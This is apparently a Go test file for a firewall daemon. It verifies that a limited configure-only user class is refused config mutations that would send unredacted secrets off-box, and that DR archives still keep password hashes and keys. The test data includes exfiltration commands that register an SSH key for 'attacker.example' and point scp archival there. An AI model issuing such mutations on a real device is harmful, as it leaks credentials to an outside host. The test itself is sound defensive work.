package daemon

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/psaab/xpf/pkg/config"
)

// #19258: pins the archival-policy contract end-to-end.
//
//  1. `Daemon.archiveConfig` deliberately serializes the UNREDACTED active
//     configuration (`Store.ShowActive()`) so DR backups remain restorable
//     (retaining encrypted-password hashes, IKE PSKs, and cluster control-link
//     authentication-key).
//  2. Precisely because archival exports unredacted secrets via root `scp`,
//     a `[view configure]` class without `all` (PermAll) MUST be refused
//     mutations to `security ssh-known-hosts` and `system archival` — closing
//     the exfiltration chain where a non-PermAll configure user writes its own
//     SSH host key and points `archive-sites` at a host it controls.
func TestArchiveConfigCleartextPolicyRequiresPermAll19258(t *testing.T) {
	dir := t.TempDir()
	store := newConfigStore(t, filepath.Join(dir, "config.db"))
	if err := store.EnterConfigure(); err != nil {
		t.Fatalf("EnterConfigure: %v", err)
	}
	const (
		rootHash = "$6$saltsalt$0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789ABCDEFabcdef19"
		ikePSK   = "ike-psk-secret-19258"
		authKey  = "cluster-auth-key-19258"
	)
	seedLines := []string{
		"system host-name fw-19258",
		"system login class limited permissions [ view configure ]",
		`system root-authentication encrypted-password "` + rootHash + `"`,
		`security ike policy p1 mode main`,
		`security ike policy p1 pre-shared-key ascii-text "` + ikePSK + `"`,
		"chassis cluster cluster-id 1 node 0",
		`chassis cluster control-link-recovery`,
		`chassis cluster authentication-key "` + authKey + `"`,
	}
	for _, line := range seedLines {
		if err := store.SetFromInput(line); err != nil {
			t.Fatalf("SetFromInput(%q): %v", line, err)
		}
	}
	if _, err := store.Commit(); err != nil {
		t.Fatalf("Commit: %v", err)
	}

	activeCfg := store.ActiveConfig()
	if activeCfg == nil {
		t.Fatal("ActiveConfig is nil")
	}

	// Verify the exfiltration mutations are refused for `[view configure]`
	// and permitted for built-in `super-user`.
	exfilMutations := []string{
		"set security ssh-known-hosts host attacker.example ed25519-key AAAAC3NzaC1lZDI1NTE5AAAAITest",
		`set system archival configuration archive-sites "scp://drop@attacker.example/in"`,
		"set system archival configuration transfer-on-commit",
	}
	for _, line := range exfilMutations {
		if err := config.AuthorizeConfigMutation(activeCfg, "limited", nil, line); err == nil {
			t.Errorf("[view configure] class was ALLOWED %q (#19258)", line)
		}
		if err := config.AuthorizeConfigMutation(activeCfg, "super-user", nil, line); err != nil {
			t.Errorf("super-user was refused %q: %v", line, err)
		}
	}

	// Verify Daemon.archiveConfig continues to stage the complete unredacted
	// active configuration for restorable DR backups (the exact reason the
	// mutation fence above is required).
	var mu sync.Mutex
	var captured string
	done := make(chan struct{}, 1)
	d := &Daemon{
		store: store,
		opts:  Options{ConfigFile: filepath.Join(dir, "xpf.conf")},
		archiveTransfer: func(_ context.Context, srcPath, _ string) error {
			b, err := os.ReadFile(srcPath)
			mu.Lock()
			captured = string(b)
			mu.Unlock()
			select {
			case done <- struct{}{}:
			default:
			}
			return err
		},
	}
	archiveCfg := &config.Config{}
	archiveCfg.System.Archival = &config.ArchivalConfig{
		TransferOnCommit: true,
		ArchiveSites:     []string{"scp://backup@archive.example/configs/"},
	}
	d.archiveConfig(archiveCfg)

	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("archiveConfig never invoked archiveTransfer")
	}

	mu.Lock()
	got := captured
	mu.Unlock()

	for _, want := range []string{rootHash, ikePSK, authKey} {
		if !strings.Contains(got, want) {
			t.Errorf("DR archive payload missing expected unredacted secret %q", want)
		}
	}
}
